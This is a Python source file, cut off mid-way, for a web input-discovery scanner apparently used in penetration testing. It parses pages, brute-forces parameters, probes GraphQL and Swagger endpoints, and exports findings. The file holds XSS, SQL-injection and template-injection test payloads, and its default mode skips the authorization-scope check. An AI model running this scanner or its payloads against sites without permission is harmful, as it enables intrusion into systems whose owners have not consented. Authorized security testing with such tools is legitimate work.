#!/usr/bin/env python3
"""
Enhanced iHunt v2.0 - Production-Ready Input Discovery
Features: Logging, Retry, Config, Enhanced Regex, Unit-Testable
"""

import requests
import re
import json
import sqlite3
import argparse
import logging
import configparser
import random
import subprocess
from urllib.parse import urljoin, urlparse, parse_qs
from bs4 import BeautifulSoup
import os
import sys
import time
from datetime import datetime
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import unittest
from unittest.mock import Mock, patch, MagicMock

class ConfigManager:
    """Configuration file handler"""
    def __init__(self, config_path="~/.ihunt/config.ini"):
        self.config_path = os.path.expanduser(config_path)
        self.defaults = {
            'DEFAULT': {
                'rate_limit': '0.5',
                'timeout': '15',
                'max_retries': '3',
                'concurrent_requests': '5',
                'log_level': 'INFO',
                'log_file': '~/.ihunt/ihunt.log',
                'database_dir': '~/.ihunt/databases',
                'wordlist_size': '50',
                'enable_termux': 'true'
            }
        }
        self.load_config()
    
    def load_config(self):
        """Load or create configuration file"""
        os.makedirs(os.path.dirname(self.config_path), exist_ok=True)
        
        if not os.path.exists(self.config_path):
            self.create_default_config()
        
        self.config = configparser.ConfigParser()
        self.config.read(self.config_path)
    
    def create_default_config(self):
        """Create default configuration file"""
        config = configparser.ConfigParser()
        config.update(self.defaults)
        
        with open(self.config_path, 'w') as f:
            config.write(f)
        
        print(f"✅ Created default config: {self.config_path}")
    
    def get(self, section, key, fallback=None):
        """Get configuration value"""
        try:
            return self.config.get(section, key, fallback=fallback)
        except:
            return self.defaults['DEFAULT'].get(key)
    
    def getint(self, section, key, fallback=None):
        """Get integer configuration value"""
        try:
            return self.config.getint(section, key, fallback=fallback)
        except:
            return int(self.defaults['DEFAULT'].get(key, 0))
    
    def getfloat(self, section, key, fallback=None):
        """Get float configuration value"""
        try:
            return self.config.getfloat(section, key, fallback=fallback)
        except:
            return float(self.defaults['DEFAULT'].get(key, 0))

class LoggerManager:
    """Centralized logging system"""
    def __init__(self, name="EnhancedIHunt", log_level="INFO", log_file="~/.ihunt/ihunt.log"):
        self.logger = logging.getLogger(name)
        self.log_level = getattr(logging, log_level.upper())
        self.log_path = os.path.expanduser(log_file)
        
        # Create log directory
        os.makedirs(os.path.dirname(self.log_path), exist_ok=True)
        
        # Configure logger
        self.logger.setLevel(self.log_level)
        self.logger.propagate = False
        
        # Clear existing handlers
        self.logger.handlers.clear()
        
        # File handler
        file_handler = logging.FileHandler(self.log_path)
        file_formatter = logging.Formatter(
            '%(asctime)s - %(name)s - %(levelname)s - %(message)s'
        )
        file_handler.setFormatter(file_formatter)
        self.logger.addHandler(file_handler)
        
        # Console handler
        console_handler = logging.StreamHandler(sys.stdout)
        console_formatter = logging.Formatter(
            '%(asctime)s - %(levelname)s - %(message)s',
            datefmt='%H:%M:%S'
        )
        console_handler.setFormatter(console_formatter)
        self.logger.addHandler(console_handler)
        
        # Termux handler (if available)
        if os.path.exists("/data/data/com.termux") and self.is_termux():
            termux_handler = logging.StreamHandler(sys.stdout)
            termux_handler.setFormatter(logging.Formatter('%(message)s'))
            self.logger.addHandler(termux_handler)
    
    def is_termux(self):
        """Check if running in Termux"""
        return "com.termux" in os.environ.get("PREFIX", "")
    
    def debug(self, msg):
        self.logger.debug(msg)
    
    def info(self, msg):
        self.logger.info(msg)
    
    def warning(self, msg):
        self.logger.warning(f"⚠️  {msg}")
    
    def error(self, msg):
        self.logger.error(f"❌ {msg}")
    
    def critical(self, msg):
        self.logger.critical(f"🔥 {msg}")

class EnhancedIHunt:
    """Main discovery engine with retry, logging, config support"""
    def __init__(self, url, mode="on-the-go", auth_file="scope.json", config_path="~/.ihunt/config.ini"):
        self.url = url
        self.mode = mode
        self.domain = urlparse(url).netloc
        self.auth_file = auth_file
        self.start_time = time.time()
        
        # Configuration
        self.config = ConfigManager(config_path)
        
        # Logging
        log_level = self.config.get('DEFAULT', 'log_level', 'INFO')
        self.logger = LoggerManager("EnhancedIHunt", log_level).logger
        
        # Database
        self.db_path = self.init_database()
        
        # Authorization
        self.authorized_targets = self.load_authorization() if mode == "compliance" else []
        
        # Session with retry mechanism
        self.session = self.create_retry_session()
        
        # Discovery tracking
        self.frameworks = []
        self.stats = {
            'total_requests': 0,
            'failed_requests': 0,
            'retried_requests': 0
        }
        
        self.logger.info(f"Starting Enhanced iHunt v2.0 [{mode.upper()} MODE]")
        self.logger.info(f"Target: {url}")
    
    def init_database(self):
        """Initialize SQLite database with schema versioning"""
        db_dir = os.path.expanduser(self.config.get('DEFAULT', 'database_dir'))
        os.makedirs(db_dir, exist_ok=True)
        
        path = os.path.join(db_dir, f"{self.mode}_{self.domain}.db")
        self.db = sqlite3.connect(path)
        c = self.db.cursor()
        
        # Schema version check
        c.execute('''CREATE TABLE IF NOT EXISTS schema_version (
            version INTEGER PRIMARY KEY,
            applied_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )''')
        
        # Core tables
        if self.mode == "compliance":
            c.execute('''CREATE TABLE IF NOT EXISTS discovery_sessions (
                id INTEGER PRIMARY KEY,
                target_url TEXT NOT NULL,
                target_domain TEXT NOT NULL,
                session_start TIMESTAMP NOT NULL,
                session_duration REAL,
                frameworks_found TEXT,
                total_requests INTEGER,
                failed_requests INTEGER,
                UNIQUE(target_url, session_start)
            )''')
            
            c.execute('''CREATE TABLE IF NOT EXISTS framework_detection (
                id INTEGER PRIMARY KEY,
                session_id INTEGER,
                url TEXT,
                framework_name TEXT,
                detection_method TEXT,
                confidence REAL,
                detection_time TIMESTAMP,
                FOREIGN KEY(session_id) REFERENCES discovery_sessions(id)
            )''')
        
        c.execute('''CREATE TABLE IF NOT EXISTS inputs (
            id INTEGER PRIMARY KEY,
            url TEXT NOT NULL,
            param_name TEXT NOT NULL,
            param_type TEXT,
            source TEXT,
            visibility TEXT,
            framework TEXT,
            confidence REAL,
            detection_method TEXT,
            appears_after TEXT,
            element_location TEXT,
            discovery_time TIMESTAMP,
            tested INTEGER DEFAULT 0,
            vulnerability TEXT,
            evidence TEXT,
            session_id INTEGER,
            UNIQUE(url, param_name),
            FOREIGN KEY(session_id) REFERENCES discovery_sessions(id)
        )''')
        
        # Indexes for performance
        c.execute('CREATE INDEX IF NOT EXISTS idx_url ON inputs(url)')
        c.execute('CREATE INDEX IF NOT EXISTS idx_confidence ON inputs(confidence)')
        c.execute('CREATE INDEX IF NOT EXISTS idx_visibility ON inputs(visibility)')
        
        self.db.commit()
        self.logger.debug(f"Database initialized: {path}")
        return path
    
    def create_retry_session(self):
        """Create requests session with exponential backoff retry"""
        session = requests.Session()
        session.headers.update({
            'User-Agent': self.config.get('DEFAULT', 'user_agent', 
                'Mozilla/5.0 (Mobile; Termux) AppleWebKit/537.36'),
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive'
        })
        
        # Retry strategy
        retry_strategy = Retry(
            total=self.config.getint('DEFAULT', 'max_retries', 3),
            backoff_factor=1,
            status_forcelist=[429, 500, 502, 503, 504],
            allowed_methods=["HEAD", "GET", "OPTIONS", "POST"]
        )
        
        adapter = HTTPAdapter(max_retries=retry_strategy, 
                             pool_maxsize=self.config.getint('DEFAULT', 'concurrent_requests', 5))
        session.mount("http://", adapter)
        session.mount("https://", adapter)
        
        return session
    
    def load_authorization(self):
        """Load authorization scope with validation"""
        try:
            with open(self.auth_file, 'r') as f:
                auth = json.load(f)
                targets = auth.get('authorized_targets', [])
                self.logger.info(f"Loaded {len(targets)} authorized targets")
                return targets
        except Exception as e:
            self.logger.error(f"Failed to load authorization: {e}")
            sys.exit(1)
    
    def is_authorized(self, url):
        """Check if URL is in authorization scope"""
        if self.mode != "compliance":
            return True
        
        parsed = urlparse(url)
        domain = parsed.netloc.lower()
        
        for target in self.authorized_targets:
            target = target.lower()
            if target.startswith('*.'):
                if domain.endswith(target[2:]):
                    self.logger.debug(f"Authorization match: {domain} matches {target}")
                    return True
            elif '*' in target:
                if re.match(target.replace('*', '.*'), domain):
                    self.logger.debug(f"Authorization match: {domain} matches pattern {target}")
                    return True
            elif domain == target:
                self.logger.debug(f"Authorization match: {domain}")
                return True
        
        self.logger.warning(f"UNAUTHORIZED TARGET: {domain}")
        return False
    
    def rate_limit_request(self):
        """Rate limit with jitter for mobile networks"""
        base_delay = 1.0 / self.config.getfloat('DEFAULT', 'rate_limit', 0.5)
        jitter = random.uniform(0.1, 0.3)
        time.sleep(base_delay + jitter)
    
    def make_request(self, url, method="GET", **kwargs):
        """Execute request with retry and error handling"""
        timeout = self.config.getint('DEFAULT', 'timeout', 15)
        kwargs['timeout'] = kwargs.get('timeout', timeout)
        kwargs['verify'] = kwargs.get('verify', False)
        
        try:
            self.rate_limit_request()
            self.stats['total_requests'] += 1
            
            response = self.session.request(method, url, **kwargs)
            
            # Log response details
            self.logger.debug(f"Request: {method} {url} -> {response.status_code}")
            
            if response.status_code >= 400:
                self.logger.warning(f"HTTP {response.status_code} for {url}")
            
            return response
        
        except requests.exceptions.RequestException as e:
            self.stats['failed_requests'] += 1
            self.logger.error(f"Request failed: {url} - {e}")
            return None

# DISCOVERY PHASES
    def discover_static(self, url, html_content):
        """Static HTML analysis with location tracking"""
        self.logger.info("Phase 1: Static HTML analysis")
        inputs = []
        soup = BeautifulSoup(html_content, 'html.parser')
        
        # Process forms
        for form in soup.find_all('form'):
            action = urljoin(url, form.get('action', url))
            method = form.get('method', 'GET').upper()
            
            self.logger.debug(f"Processing form: {action} [{method}]")
            
            for inp in form.find_all(['input', 'textarea', 'select', 'button']):
                param_name = inp.get('name') or inp.get('id')
                if not param_name:
                    continue
                
                location = self.get_element_location(inp) if self.mode == "compliance" else None
                
                inputs.append({
                    'url': action,
                    'param_name': param_name,
                    'param_type': inp.get('type', 'text'),
                    'source': 'html_form',
                    'visibility': self.check_visibility(inp),
                    'framework': 'none',
                    'confidence': 1.0,
                    'detection_method': 'static_parser',
                    'appears_after': 'page_load',
                    'element_location': json.dumps(location) if location else None
                })
        
        self.logger.info(f"Found {len(inputs)} static inputs")
        return inputs
    
    def check_visibility(self, element):
        """Enhanced visibility detection"""
        style = element.get('style', '')
        classes = element.get('class', [])
        
        if element.get('type') == 'hidden':
            return 'type_hidden'
        elif 'display:none' in style or 'visibility:hidden' in style:
            return 'css_hidden'
        elif 'position:absolute' in style and any(pos in style for pos in ['left:-9999px', 'top:-9999px']):
            return 'off_screen'
        elif any(cls in classes for cls in ['hidden', 'd-none', 'invisible', 'sr-only']):
            return 'class_hidden'
        elif element.get('aria-hidden') == 'true':
            return 'aria_hidden'
        elif any(keyword in str(element) for keyword in ['opacity:0', 'width:0', 'height:0']):
            return 'dimension_hidden'
        else:
            return 'visible'
    
    def get_element_location(self, element):
        """Get detailed element location for compliance"""
        location = {}
        
        if element.parent:
            location['parent_tag'] = element.parent.name
            location['parent_id'] = element.parent.get('id', '')
            location['parent_class'] = element.parent.get('class', '')
        
        form = element.find_parent('form')
        if form:
            location['form_action'] = form.get('action', '')
            location['form_method'] = form.get('method', 'GET').upper()
            location['form_enctype'] = form.get('enctype', '')
            location['form_id'] = form.get('id', '')
        
        return location
    
    def discover_js(self, url, html_content):
        """Enhanced JavaScript analysis"""
        self.logger.info("Phase 2: JavaScript analysis")
        inputs = []
        frameworks = []
        
        js_content = self.extract_js_content(url, html_content)
        
        for js in js_content:
            # Framework detection
            if self.mode == "compliance":
                frameworks.extend(self.detect_frameworks(js))
            
            # React patterns (enhanced)
            react_inputs = self.extract_react_inputs(js)
            inputs.extend(react_inputs)
            
            # Vue patterns
            vue_inputs = self.extract_vue_inputs(js)
            inputs.extend(vue_inputs)
            
            # Angular patterns
            angular_inputs = self.extract_angular_inputs(js)
            inputs.extend(angular_inputs)
            
            # Dynamic creation
            dynamic_inputs = self.extract_dynamic_creation(js)
            inputs.extend(dynamic_inputs)
            
            # API calls
            api_inputs = self.extract_api_calls(js, url)
            inputs.extend(api_inputs)
        
        if frameworks and self.mode == "compliance":
            self.frameworks = list(set(frameworks))
            self.logger.info(f"Frameworks detected: {', '.join(self.frameworks)}")
        
        self.logger.info(f"Found {len(inputs)} JavaScript inputs")
        return inputs
    
    def extract_react_inputs(self, js):
        """Enhanced React input extraction"""
        inputs = []
        
        # useState patterns
        react_patterns = [
            r'useState\(["\']([^"\']+)["\']\s*,\s*[^)]*\)',
            r'this\.state\s*=\s*\{([^}]+)\}',
            r'setState\(\{([^}]+)\}\)',
            r'useState\(\'\'\)\[0\]\s*===\s*["\']([^"\']+)["\']'
        ]
        
        for pattern in react_patterns:
            matches = re.findall(pattern, js, re.MULTILINE | re.DOTALL)
            for match in matches:
                if isinstance(match, tuple):
                    match = match[0]
                
                # Handle object destructuring
                if '{' in match:
                    props = re.findall(r'(\w+):', match)
                    for prop in props:
                        inputs.append({
                            'url': 'react_component',
                            'param_name': prop,
                            'param_type': 'react_state',
                            'source': 'javascript_react',
                            'visibility': 'dynamic',
                            'framework': 'react',
                            'confidence': 0.8,
                            'detection_method': 'regex_parser',
                            'appears_after': 'component_mount'
                        })
                else:
                    inputs.append({
                        'url': 'react_component',
                        'param_name': match,
                        'param_type': 'react_state',
                        'source': 'javascript_react',
                        'visibility': 'dynamic',
                        'framework': 'react',
                        'confidence': 0.85,
                        'detection_method': 'regex_parser',
                        'appears_after': 'component_mount'
                    })
        
        return inputs
    
    def extract_vue_inputs(self, js):
        """Extract Vue v-model and data patterns"""
        inputs = []
        
        vue_patterns = [
            r'v-model=["\']([^"\']+)["\']',
            r'data\(\)\s*\{\s*return\s*\{([^}]+)\}',
            r'computed:\s*\{([^}]+)\}',
            r'watch:\s*\{([^}]+)\}'
        ]
        
        for pattern in vue_patterns:
            matches = re.findall(pattern, js, re.DOTALL)
            for match in matches:
                if isinstance(match, str) and ':' in match:
                    props = re.findall(r'(\w+):', match)
                    for prop in props:
                        inputs.append(self.create_vue_input(prop))
                else:
                    inputs.append(self.create_vue_input(match))
        
        return inputs
    
    def create_vue_input(self, prop_name):
        """Create Vue input structure"""
        return {
            'url': 'vue_component',
            'param_name': prop_name,
            'param_type': 'vue_model',
            'source': 'javascript_vue',
            'visibility': 'dynamic',
            'framework': 'vue',
            'confidence': 0.8,
            'detection_method': 'regex_parser',
            'appears_after': 'component_mount'
        }
    
    def extract_angular_inputs(self, js):
        """Extract Angular ng-model and scope patterns"""
        inputs = []
        
        angular_patterns = [
            r'ng-model=["\']([^"\']+)["\']',
            r'\$scope\.(\w+)\s*=',
            r'this\.(\w+)\s*=\s*.*;'
        ]
        
        for pattern in angular_patterns:
            matches = re.findall(pattern, js)
            for match in matches:
                inputs.append({
                    'url': 'angular_component',
                    'param_name': match,
                    'param_type': 'angular_model',
                    'source': 'javascript_angular',
                    'visibility': 'dynamic',
                    'framework': 'angular',
                    'confidence': 0.75,
                    'detection_method': 'regex_parser',
                    'appears_after': 'digest_cycle'
                })
        
        return inputs
    
    def extract_dynamic_creation(self, js):
        """Extract document.createElement patterns"""
        inputs = []
        
        patterns = [
            r'document\.createElement\(["\'](input|textarea|select)["\'][^}]*name=["\']([^"\']+)["\']',
            r'\.append\([\'"]<input[^>]+name=["\']([^"\']+)["\']',
            r'\.html\([\'"]<input[^>]+name=["\']([^"\']+)["\']'
        ]
        
        for pattern in patterns:
            matches = re.findall(pattern, js, re.IGNORECASE)
            for match in matches:
                param_name = match[1] if isinstance(match, tuple) else match
                inputs.append({
                    'url': 'dynamic_creation',
                    'param_name': param_name,
                    'param_type': 'js_created',
                    'source': 'javascript_dynamic',
                    'visibility': 'dynamic',
                    'framework': 'none',
                    'confidence': 0.7,
                    'detection_method': 'regex_parser',
                    'appears_after': 'dom_manipulation'
                })
        
        return inputs
    
    def extract_api_calls(self, js, base_url):
        """Extract fetch/axios/ajax API calls"""
        inputs = []
        
        api_patterns = [
            # fetch patterns
            r'fetch\(["\']([^"\']+)["\'][^)]*\)',
            r'fetch\([^,]+,\s*\{[^}]*body:\s*["\']([^"\']+)["\'][^}]*\}',
            # axios patterns  
            r'axios\.(get|post|put|delete)\(["\']([^"\']+)["\'][^)]*\)',
            r'axios\([^)]*url:\s*["\']([^"\']+)["\'][^)]*\)',
            # jQuery patterns
            r'\$\.(get|post)\(["\']([^"\']+)["\'][^)]*\)',
            r'\$\.ajax\(\{[^}]*url:\s*["\']([^"\']+)["\'][^}]*\}',
            # XMLHttpRequest
            r'\.open\(["\'](GET|POST)["\'],\s*["\']([^"\']+)["\']'
        ]
        
        for pattern in api_patterns:
            matches = re.findall(pattern, js, re.IGNORECASE)
            for match in matches:
                endpoint = match[1] if isinstance(match, tuple) else match
                full_url = urljoin(base_url, endpoint)
                
                inputs.append({
                    'url': full_url,
                    'param_name': 'api_endpoint',
                    'param_type': 'api_call',
                    'source': 'javascript_api',
                    'visibility': 'visible',
                    'framework': 'none',
                    'confidence': 0.9,
                    'detection_method': 'regex_parser',
                    'appears_after': 'api_call'
                })
        
        return inputs
    
    def extract_js_content(self, url, html_content):
        """Extract JavaScript content with size limits"""
        js_urls = re.findall(r'<script[^>]+src=["\']([^"\']+)["\']', html_content)
        inline_scripts = re.findall(r'<script[^>]*>(.*?)</script>', html_content, re.DOTALL)
        
        all_js = []
        max_js_size = 100000  # 100KB limit for mobile
        
        # Fetch external scripts
        for js_url in js_urls[:3]:  # Limit to 3 scripts for mobile
            try:
                full_url = urljoin(url, js_url)
                response = self.make_request(full_url)
                
                if response and response.status_code == 200:
                    content = response.text[:max_js_size]
                    all_js.append(content)
                    self.logger.debug(f"Loaded JS: {full_url} ({len(content)}B)")
            
            except Exception as e:
                self.logger.warning(f"Failed to load JS: {js_url} - {e}")
        
        # Inline scripts
        for script in inline_scripts:
            if len(script) < max_js_size:
                all_js.append(script)
        
        return all_js
    
    def detect_frameworks(self, js_content):
        """Enhanced framework detection with version extraction"""
        frameworks = []
        
        # React detection
        if any(pattern in js_content for pattern in ['React', 'react', 'react-dom', 'useState', 'useEffect']):
            version = re.search(r'react[^@]*@(\d+\.\d+\.\d+)', js_content)
            frameworks.append(f"react{version.group(1) if version else ''}")
        
        # Vue detection
        if any(pattern in js_content for pattern in ['Vue', 'vue', 'v-model', 'Vue.component']):
            version = re.search(r'vue[^@]*@(\d+\.\d+\.\d+)', js_content)
            frameworks.append(f"vue{version.group(1) if version else ''}")
        
        # Angular detection
        if any(pattern in js_content for pattern in ['angular', 'ng-', '@Component', 'Injector']):
            version = re.search(r'angular[^@]*@(\d+\.\d+\.\d+)', js_content)
            frameworks.append(f"angular{version.group(1) if version else ''}")
        
        # jQuery detection
        if 'jquery' in js_content.lower() or '$(' in js_content:
            version = re.search(r'jquery.*([\d\.]+)', js_content, re.IGNORECASE)
            frameworks.append(f"jquery{version.group(1) if version else ''}")
        
        # Modern frameworks
        if any(pattern in js_content for pattern in ['svelte', 'SvelteComponent']):
            frameworks.append("svelte")
        
        if any(pattern in js_content for pattern in ['Alpine', 'x-data', 'x-show']):
            frameworks.append("alpinejs")
        
        return frameworks
    
    def bruteforce_params(self, url):
        """Brute-force with enhanced detection logic"""
        self.logger.info("Phase 3: Parameter brute-force")
        inputs = []
        
        wordlist_size = self.config.getint('DEFAULT', 'wordlist_size', 50)
        wordlist = self.get_wordlist()[:wordlist_size]
        
        for param in wordlist:
            try:
                test_url = f"{url}?{param}=enhanced_hunt_test_12345"
                response = self.make_request(test_url)
                
                if response is None:
                    continue
                
                # Detection logic
                if response.status_code == 200:
                    content = response.text
                    
                    # Check for reflection
                    if 'enhanced_hunt_test_12345' in content:
                        inputs.append(self.create_brute_input(param, 'reflection'))
                        self.logger.debug(f"Parameter reflected: {param}")
                    
                    # Check for error messages
                    elif any(error in content.lower() for error in ['error', 'exception', 'warning']):
                        inputs.append(self.create_brute_input(param, 'error_triggered'))
                        self.logger.debug(f"Parameter triggered error: {param}")
                    
                    # Check for response size change
                    elif len(content) > 1000:  # Arbitrary threshold
                        inputs.append(self.create_brute_input(param, 'size_change'))
                        self.logger.debug(f"Parameter changed response: {param}")
                
                elif response.status_code in [302, 301]:
                    inputs.append(self.create_brute_input(param, 'redirect'))
                    self.logger.debug(f"Parameter caused redirect: {param}")
            
            except Exception as e:
                self.logger.warning(f"Brute-force error for {param}: {e}")
        
        self.logger.info(f"Brute-force found {len(inputs)} parameters")
        return inputs
    
    def create_brute_input(self, param_name, detection_type):
        """Create brute-force input structure"""
        return {
            'url': self.url,
            'param_name': param_name,
            'param_type': 'unknown',
            'source': f'bruteforce_{detection_type}',
            'visibility': 'hidden',
            'framework': 'none',
            'confidence': 0.6,
            'detection_method': 'parameter_pollution',
            'appears_after': 'parameter_test'
        }
    
    def get_wordlist(self):
        """Get parameter wordlist with mode-based size"""
        core = [
            'id', 'user_id', 'uid', 'account_id', 'profile_id', 'debug', 'test',
            'admin', 'source', 'view_source', 'redirect', 'url', 'next', 'return',
            'callback', 'file', 'upload', 'avatar', 'image', 'search', 'q', 'query',
            'page', 'limit', 'offset', 'filter', 'sort', 'order', 'view', 'action',
            'mode', 'lang', 'locale', 'token', 'api_key', 'session', 'role',
            'type', 'category', 'status', 'format', 'path', 'folder', 'filename'
        ]
        
        if self.mode == "compliance":
            extended = [
                '_debug', 'jsdebug', 'testing', 'test_mode', 'environment',
                'private', 'public', 'secret', 'hash', 'signature', 'nonce',
                'validate', 'verify', 'origin', 'referer', 'fallback', 'success_url',
                'error_url', 'logout_url', 'form_id', 'do', 'task', 'job',
                'function', 'charset', 'encoding', 'env', 'var', 'username',
                'email', 'phone', 'remember', 'remember_me', 'csrf', '_token'
            ]
            return core + extended
        
        return core
    
    def discover_api(self, url):
        """API and GraphQL discovery"""
        self.logger.info("Phase 4: API discovery")
        inputs = []
        
        # GraphQL
        graphql_tests = [
            {'query': '{__schema{types{name}}}', 'type': 'introspection'},
            {'query': 'query{user{id}}', 'type': 'simple_query'}
        ]
        
        for test in graphql_tests:
            try:
                response = self.make_request(
                    f"{url}/graphql",
                    method="POST",
                    json={'query': test['query']},
                    headers={'Content-Type': 'application/json'}
                )
                
                if response and response.status_code == 200:
                    data = response.json()
                    if 'data' in data or 'errors' in data:
                        inputs.append({
                            'url': f"{url}/graphql",
                            'param_name': 'query',
                            'param_type': 'graphql',
                            'source': 'introspection',
                            'visibility': 'visible',
                            'framework': 'none',
                            'confidence': 1.0,
                            'detection_method': test['type'],
                            'appears_after': 'api_test'
                        })
                        self.logger.info("GraphQL endpoint discovered")
                        break
            
            except Exception as e:
                self.logger.debug(f"GraphQL test failed: {e}")
        
        # Swagger/OpenAPI
        api_docs = [
            '/swagger.json', '/v2/api-docs', '/openapi.json',
            '/api-docs', '/api/v2/swagger.json', '/swagger/v1/swagger.json'
        ]
        
        for doc in api_docs:
            try:
                response = self.make_request(urljoin(url, doc))
                if response and response.status_code == 200:
                    spec = response.json()
                    if 'paths' in spec:
                        inputs.append({
                            'url': urljoin(url, doc),
                            'param_name': 'api_spec',
                            'param_type': 'openapi',
                            'source': 'api_documentation',
                            'visibility': 'visible',
                            'framework': 'none',
                            'confidence': 1.0,
                            'detection_method': 'swagger_parser',
                            'appears_after': 'documentation_fetch'
                        })
                        self.logger.info(f"API documentation found: {doc}")
                        break
            
            except Exception as e:
                self.logger.debug(f"API doc test failed: {e}")
        
        return inputs

# ORCHESTRATION & REPORTING
    def discover_all(self):
        """Main discovery orchestrator"""
        if not self.is_authorized(self.url):
            self.logger.critical("TARGET NOT AUTHORIZED FOR TESTING")
            return []
        
        session_id = None
        if self.mode == "compliance":
            session_id = self.create_discovery_session()
        
        try:
            # Core phases
            response = self.make_request(self.url)
            if not response:
                self.logger.error("Failed to connect to target")
                return []
            
            html_content = response.text
            inputs = []
            
            # Phase 1: Static
            inputs.extend(self.discover_static(self.url, html_content))
            
            # Phase 2: JavaScript
            inputs.extend(self.discover_js(self.url, html_content))
            
            # Phase 3: Brute-force
            inputs.extend(self.bruteforce_params(self.url))
            
            # Phase 4: API (compliance only)
            if self.mode == "compliance":
                inputs.extend(self.discover_api(self.url))
            
            # Deduplicate and store
            if self.mode == "compliance":
                unique_inputs = self.deduplicate_and_enhance(inputs)
                self.store_inputs_compliance(unique_inputs, session_id)
            else:
                unique_inputs = self.deduplicate_simple(inputs)
                self.store_inputs_simple(unique_inputs)
            
            duration = time.time() - self.start_time
            self.logger.info(f"Discovery complete: {len(unique_inputs)} inputs in {duration:.2f}s")
            
            # Update stats
            if self.mode == "compliance" and session_id:
                self.update_session_stats(session_id, duration)
            
            return unique_inputs
            
        except Exception as e:
            self.logger.error(f"Discovery failed: {e}", exc_info=True)
            return []
    
    def create_discovery_session(self):
        """Create compliance session record"""
        c = self.db.cursor()
        c.execute('''INSERT INTO discovery_sessions 
                    (target_url, target_domain, session_start, total_requests, failed_requests) 
                    VALUES (?, ?, ?, ?, ?)''',
                 (self.url, self.domain, datetime.now().isoformat(),
                  self.stats['total_requests'], self.stats['failed_requests']))
        self.db.commit()
        return c.lastrowid
    
    def update_session_stats(self, session_id, duration):
        """Update session with final stats"""
        c = self.db.cursor()
        c.execute('''UPDATE discovery_sessions 
                    SET session_duration = ?, frameworks_found = ?, total_requests = ?, failed_requests = ?
                    WHERE id = ?''',
                 (duration, ','.join(self.frameworks),
                  self.stats['total_requests'], self.stats['failed_requests'], session_id))
        self.db.commit()
    
    def deduplicate_simple(self, inputs):
        """Fast deduplication for on-the-go"""
        seen = set()
        unique = []
        
        for inp in inputs:
            key = f"{inp['url']}:{inp['param_name']}"
            if key not in seen:
                seen.add(key)
                unique.append(inp)
        
        return unique
    
    def deduplicate_and_enhance(self, inputs):
        """Enhanced deduplication with confidence scoring"""
        by_key = {}
        
        for inp in inputs:
            key = f"{inp['url']}:{inp['param_name']}"
            if key not in by_key or inp['confidence'] > by_key[key]['confidence']:
                by_key[key] = inp
        
        return list(by_key.values())
    
    def store_inputs_simple(self, inputs):
        """Fast storage for on-the-go mode"""
        c = self.db.cursor()
        
        for inp in inputs:
            try:
                c.execute('''INSERT OR IGNORE INTO inputs 
                            (url, param_name, param_type, source, visibility,
                             framework, confidence, detection_method) 
                            VALUES (?, ?, ?, ?, ?, ?, ?, ?)''',
                         (inp['url'], inp['param_name'], inp.get('param_type', 'text'),
                          inp['source'], inp['visibility'], inp['framework'],
                          inp['confidence'], inp['detection_method']))
            except sqlite3.Error as e:
                self.logger.warning(f"DB insert failed: {e}")
        
        self.db.commit()
    
    def store_inputs_compliance(self, inputs, session_id):
        """Full storage with metadata for compliance"""
        c = self.db.cursor()
        
        for inp in inputs:
            try:
                c.execute('''INSERT OR IGNORE INTO inputs 
                            (url, param_name, param_type, source, visibility,
                             framework, confidence, detection_method, appears_after,
                             element_location, discovery_time, session_id) 
                            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)''',
                         (inp['url'], inp['param_name'], inp.get('param_type', 'text'),
                          inp['source'], inp['visibility'], inp['framework'],
                          inp['confidence'], inp['detection_method'], inp['appears_after'],
                          inp.get('element_location'), datetime.now().isoformat(), session_id))
            except sqlite3.Error as e:
                self.logger.warning(f"DB insert failed: {e}")
        
        self.db.commit()
    
    def generate_report(self):
        """Generate comprehensive report"""
        c = self.db.cursor()
        c.execute('SELECT COUNT(*) FROM inputs')
        total = c.fetchone()[0]
        
        if total == 0:
            self.logger.info("No inputs to report")
            return
        
        c.execute('SELECT COUNT(*) FROM inputs WHERE confidence >= 0.8')
        high_conf = c.fetchone()[0]
        
        c.execute('SELECT COUNT(*) FROM inputs WHERE visibility != "visible"')
        hidden = c.fetchone()[0]
        
        print("\n" + "="*60)
        print(f"ENHANCED iHUNT v2.0 REPORT [{self.mode.upper()} MODE]")
        print("="*60)
        print(f"📊 Total Inputs: {total}")
        print(f"🎯 High Confidence (≥0.8): {high_conf}")
        print(f"👻 Hidden: {hidden}")
        
        if self.mode == "compliance":
            c.execute('SELECT frameworks_found FROM discovery_sessions LIMIT 1')
            frameworks = c.fetchone()
            if frameworks and frameworks[0]:
                print(f"🧩 Frameworks: {frameworks[0]}")
        
        # Show top inputs
        print("\n[+] Top High-Confidence Inputs:")
        c.execute('''SELECT param_name, param_type, visibility, confidence, url 
                    FROM inputs WHERE confidence >= 0.8 
                    ORDER BY confidence DESC LIMIT 5''')
        
        for inp in c.fetchall():
            param, ptype, vis, conf, url = inp
            flags = []
            if vis != 'visible':
                flags.append(f"HIDDEN({vis})")
            print(f"  • {param} ({ptype}) - {conf:.2f} {' '.join(flags)}")
            print(f"    📍 {url}")
        
        print("="*60)
    
    def export_for_testing(self, threshold=0.7):
        """Export inputs with payloads"""
        c = self.db.cursor()
        c.execute('''SELECT url, param_name, param_type, visibility, confidence 
                    FROM inputs WHERE confidence >= ?''', (threshold,))
        
        inputs = c.fetchall()
        
        export_data = {
            'mode': self.mode,
            'export_time': datetime.now().isoformat(),
            'threshold': threshold,
            'total_inputs': len(inputs),
            'inputs': []
        }
        
        for inp in inputs:
            url, param, ptype, vis, conf = inp
            export_data['inputs'].append({
                'url': url,
                'param': param,
                'type': ptype,
                'hidden': vis != 'visible',
                'confidence': conf,
                'payloads': self.get_payloads_for_type(ptype)
            })
        
        filename = f"ihunt_{self.mode}_export.json"
        with open(filename, 'w') as f:
            json.dump(export_data, f, indent=2)
        
        self.logger.info(f"Exported {len(inputs)} inputs to {filename}")
        print(f"\n✅ Exported to {filename}")
    
    def get_payloads_for_type(self, param_type):
        """Get context-aware payloads"""
        payloads = {
            'text': [
                '<script>alert(document.domain)</script>',
                '"><img src=x onerror=alert(1)>',
                "' OR '1'='1",
                '1 UNION SELECT NULL,user(),version()--',
                '${7*7}',
                '{{7*7}}'
            ],
            'number': [
                '999999',
                '-1',
                '0',
                '1 OR 1=1',
                '${7*7}'
            ],
            'file': [
